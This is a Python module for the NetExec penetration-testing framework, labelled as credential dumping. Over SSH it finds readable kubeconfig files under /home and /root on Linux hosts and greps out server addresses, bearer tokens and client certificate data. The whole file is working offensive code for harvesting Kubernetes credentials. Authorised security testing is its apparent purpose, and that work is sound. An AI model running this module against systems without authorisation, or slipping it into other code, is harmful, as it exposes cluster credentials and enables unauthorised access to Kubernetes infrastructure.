from nxc.helpers.misc import CATEGORY


class NXCModule:
    """
    Locate Kubernetes client configuration and tokens on Linux hosts.

    Module by meisterlos
    """

    name = "kube-config"
    description = (
        "Find .kube/config and related kubeconfig files readable by the current user."
    )
    supported_protocols = ["ssh"]
    category = CATEGORY.CREDENTIAL_DUMPING

    def __init__(self):
        self.search_path = "/home /root"

    def options(self, context, module_options):
        r"""SEARCH_PATH    find roots (default: "/home /root")"""
        if "SEARCH_PATH" in module_options:
            self.search_path = module_options["SEARCH_PATH"]

    def on_login(self, context, connection):
        if getattr(connection, "server_os_platform", "") != "Linux":
            context.log.display("Target is not Linux; skipping kube-config")
            return

        payload = (
            f"find {self.search_path} -type f \\( -path '*/.kube/config' -o -name 'kubeconfig' "
            "-o -path '*/.kube/*.yaml' -o -path '*/.kube/*.yml' \\) -readable 2>/dev/null"
        )
        output = connection.execute(f'/bin/bash -c "{payload}"')
        if not output:
            context.log.fail("No kubeconfig files found")
            return

        context.log.success("Kubeconfig paths:")
        for line in output.splitlines():
            path = line.rstrip()
            if not path:
                continue
            context.log.highlight(path)
            snippet = connection.execute(
                f"/bin/bash -c \"grep -E 'server:|token:|client-certificate-data:' '{path}' 2>/dev/null | head -5\""
            )
            if snippet:
                for sl in snippet.splitlines():
                    context.log.display(f"  {sl.rstrip()[:200]}")
